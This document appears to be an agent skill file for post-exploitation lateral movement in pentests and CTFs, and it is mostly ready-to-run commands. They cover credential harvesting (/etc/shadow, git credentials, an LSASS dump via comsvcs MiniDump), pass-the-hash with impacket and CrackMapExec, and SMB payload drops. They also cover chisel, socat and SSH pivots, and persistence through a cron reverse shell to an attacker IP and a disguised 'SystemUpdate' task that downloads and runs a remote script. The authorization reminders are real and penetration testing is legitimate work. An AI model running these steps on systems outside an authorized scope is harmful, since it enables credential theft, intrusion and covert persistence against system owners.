---
name: lateral-movement
description: Post-exploitation lateral movement - credential reuse, pass-the-hash (impacket), WMI/SMB exec, SSH key harvesting, network pivot (chisel, socat), light persistence, cleanup.
---

# Lateral Movement

After initial compromise of one authorized machine, move to other authorized machines in the same environment. Only for lab/CTF or authorized pentest engagements.

---

## Scope & Authorization reminder

| Rule | Detail |
|---|---|
| Authorized scope only | Only machines in the authorized lab/CTF network or pentest scope. Never touch hosts outside the defined range. |
| No credential theft beyond proof | Harvest credentials only within the authorized environment; never exfiltrate real user data outside the lab. |
| No destructive persistence | Persistence is only for lab/CTF; never create persistence on production machines unless explicitly required and authorized. |
| Minimal footprint | Avoid noisy scans; use targeted access. Note the time of each action. |
| Clean up | At the end, remove any accounts, services, cron jobs, or files created during movement (unless the engagement requires keeping access). |
| Log everything | Record each host accessed, credentials used (masked in the report), and actions taken. |

---

## Roadmap

```
Phase 0 Network discovery from owned box
  → Phase 1 Credential harvesting on owned box
  → Phase 2 Credential reuse & pass-the-hash
  → Phase 3 Remote execution (SMB/WMI/WinRM/SSH)
  → Phase 4 SSH key harvesting (Linux)
  → Phase 5 Network pivot & tunneling
  → Phase 6 Light persistence (lab only)
  → Phase 7 Cleanup
```

---

## Phase 0 — Network discovery from owned box

```bash
ip addr; ip route; cat /etc/resolv.conf   # Linux
ipconfig /all; route print                # Windows

# Discover live hosts in the local subnet (low-noise)
for ip in $(seq 1 254); do
  (ping -c1 -W1 10.0.0.$ip > /dev/null 2>&1 && echo "10.0.0.$ip alive") &
done; wait
# Or a faster/port-based approach
nmap -sn <subnet/24> -oN liveness.txt
nmap -sT -p 22,445,3389 <subnet/24> -oN open_ports.txt
```

Use the owned box's own route table to see if there's a second subnet (pivoting target).

---

## Phase 1 — Credential harvesting on owned box

### Linux

```bash
# SSH keys, history, configs
find / -name id_rsa -o -name id_ed25519 2>/dev/null | head -10
cat ~/.ssh/known_hosts; cat /home/*/.bash_history 2>/dev/null
grep -riE "password|pass|passwd" /etc/ /var/www/ 2>/dev/null | head -20
# Git credentials
cat ~/.git-credentials 2>/dev/null; cat ~/.netrc 2>/dev/null
# MySQL/Postgres config creds
grep -rE "password" /etc/mysql/ /etc/postgresql/ 2>/dev/null | head -10
# /etc/shadow (if readable)
cat /etc/shadow 2>/dev/null | head -5
```

### Windows

```powershell
# Saved credentials (cmdkey)
cmdkey /list
# If the current user has saved credentials, use runas with them
runas /user:DOMAIN\user /savecred /profile "cmd.exe /c whoami > C:\Temp\whoami.txt"

# Browser-saved credentials (lab machines only)
# Chrome/Edge/IE credentials are DPAPI-encrypted; use SharpDPAPI or Mimikatz (authorized only)

# LSASS dump (lab only, authorized) — via comsvcs.dll MiniDump
rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump <lsass_pid> C:\Windows\Temp\lsass.dmp full
# Parse with pypykatz
pypykatz lsa minidump lsass.dmp
```

---

## Phase 2 — Credential reuse & pass-the-hash

If the same local admin password or the same domain user's NTLM hash exists on multiple machines, you can move laterally.

```bash
# Pass-the-hash with impacket (Linux attacker box)
# Get hash format: LM:NTLM or just NTLM
impacket-psexec -hashes :<NTLM> DOMAIN/user@<target_ip>
impacket-wmiexec -hashes :<NTLM> DOMAIN/user@<target_ip>
impacket-smbexec -hashes :<NTLM> DOMAIN/user@<target_ip>
impacket-atexec -hashes :<NTLM> DOMAIN/user@<target_ip> "cmd.exe /c whoami"

# Or with CrackMapExec
crackmapexec smb <subnet/24> -u user -H <NTLM> --local-auth
# This shows which machines in the subnet accept the hash → lateral targets
```

Note: `--local-auth` works when the user is a local admin; for domain auth, drop that flag.

---

## Phase 3 — Remote execution

### SMB / WMI / WinRM (Windows)

```bash
# SMB exec
impacket-psexec DOMAIN/user@<target> "cmd.exe /c whoami"
# WMI exec
impacket-wmiexec DOMAIN/user@<target> "cmd.exe /c whoami"
# WinRM (if enabled)
crackmapexec winrm <target> -u user -p password -x "whoami"
# SMB share enumeration
smbclient -L //<target>/ -U 'DOMAIN\user%password'
# Mount a share and drop a payload
smbclient //target/C$ -U 'DOMAIN\user%password' -c 'put payload.exe \Temp\payload.exe'
```

### SSH (Linux)

```bash
# With password
ssh user@<target> "whoami"
# With key
ssh -i /tmp/id_rsa user@<target> "whoami"
# If password auth is disabled, look for key-based access (Phase 4)
```

---

## Phase 4 — SSH key harvesting (Linux)

```bash
# Enumerate SSH keys on the owned box
find / -name authorized_keys 2>/dev/null | head -10
find / -name id_rsa -o -name id_ed25519 -o -name "*.pem" 2>/dev/null | head -10

# If we have a private key from the owned box, try it on other machines
for target in $(cat /tmp/targets.txt); do
  ssh -i /path/to/key -o StrictHostKeyChecking=no user@$target "whoami" 2>/dev/null && echo "WORKS on $target"
done

# Check if we can read root's keys
ls -la /root/.ssh/ 2>/dev/null
```

---

## Phase 5 — Network pivot & tunneling

When the next target is only reachable from the owned box:

```bash
# chisel (recommended)
# On your attacker box:
chisel server -p 8000 --reverse
# On the owned box:
chisel client <YOURIP>:8000 R:3389:<next_target_ip>:3389
# Now RDP to 127.0.0.1:3389 on your box → reaches next_target

# socat (simple forward)
# On the owned box:
socat TCP-LISTEN:8080,fork TCP:<next_target>:80
# On your box: curl http://<owned_ip>:8080/ → hits next_target

# SSH local port forward
ssh -L 8080:<next_target>:80 user@<owned_box> -N
# Now: curl http://localhost:8080/ → hits next_target via owned_box

# SSH dynamic (SOCKS proxy)
ssh -D 9050 user@<owned_box> -N
# Then: proxychains nmap -sT <next_target> -p 22,80,445
```

Choose based on whether you need a single port, full SOCKS, or DNS. chisel is usually easiest.

---

## Phase 6 — Light persistence (lab/CTF only)

Keep access in case the shell dies:

```bash
# Linux: cron-based
(crontab -l 2>/dev/null; echo "* * * * * bash -c 'bash -i >& /dev/tcp/<YOURIP>/4444 0>&1'") | crontab -
# Or add an SSH key to authorized_keys
echo "<your-pubkey>" >> /root/.ssh/authorized_keys 2>/dev/null

# Windows: scheduled task (lab only)
schtasks /create /tn "SystemUpdate" /tr "powershell -c IEX(New-Object Net.WebClient).DownloadString('http://<IP>/rev.ps1')" /sc onlogon /ru SYSTEM
```

**Never** use persistence on real production machines unless explicitly authorized in writing.

---

## Phase 7 — Cleanup

Remove everything you created (unless persistence is the goal):

```bash
# Linux
crontab -l | grep -v "reverse-shell" | crontab -
rm -f /tmp/*.sh /tmp/rootbash /path/to/dropped/binary
# Remove added SSH keys
sed -i '/<your-pubkey>/d' /root/.ssh/authorized_keys /home/*/.ssh/authorized_keys

# Windows
schtasks /delete /tn "SystemUpdate" /f
del C:\Windows\Temp\*.exe C:\Windows\Temp\payload.ps1 2>$null
# Remove added users
net user <added-user> /delete 2>$null
```

Document everything you created and removed for the report.

---

## Verification

- [ ] At least one additional machine accessed with proof (whoami/hostname output).
- [ ] Credential source documented (which file/dump/technique).
- [ ] Network path documented (which tunneling technique, which ports).
- [ ] All artifacts cleaned up, or persistence explicitly authorized and documented.

---

## Common failures

| Failure | Fix / alternative |
|---|---|
| No credentials found on owned box | Try more search paths (history files, config files, browser data); if lab, consider dumping LSASS (Windows) or /etc/shadow (Linux) if authorized |
| Pass-the-hash rejected | Target may enforce SMB signing or accept only NTLMv2; try `impacket-smbexec` or Kerberos-based auth if you have a TGT |
| SMB access denied (local admin required) | Use domain credentials, or find a local admin account; `--local-auth` only works for local admins |
| WinRM disabled | Fall back to SMB/PsExec, WMI, or scheduled-task-based execution |
| SSH key doesn't work on next target | Keys may be host-specific; check for `known_hosts` entries that hint at which hosts are reachable |
| Tunneling fails (firewall) | Try different ports (443, 53, 80), different protocols (DNS tunneling), or a SOCKS proxy instead of port forwarding |
| Pivot too slow | Use chisel with SOCKS mode rather than individual port forwards; reduce scan sizes |
| Persistence triggered EDR | In lab, this is fine; in real engagements, avoid persistence unless required and authorized |
| Cleanup incomplete | Keep a list of everything you create from the start; easier to clean up |

---

## Definition of done

- [ ] Lateral movement achieved to at least one additional authorized machine.
- [ ] Credential source and tunneling technique documented.
- [ ] All artifacts cleaned up, or persistence documented as authorized.
- [ ] Full movement path recorded for the report (host → technique → credential → next host).
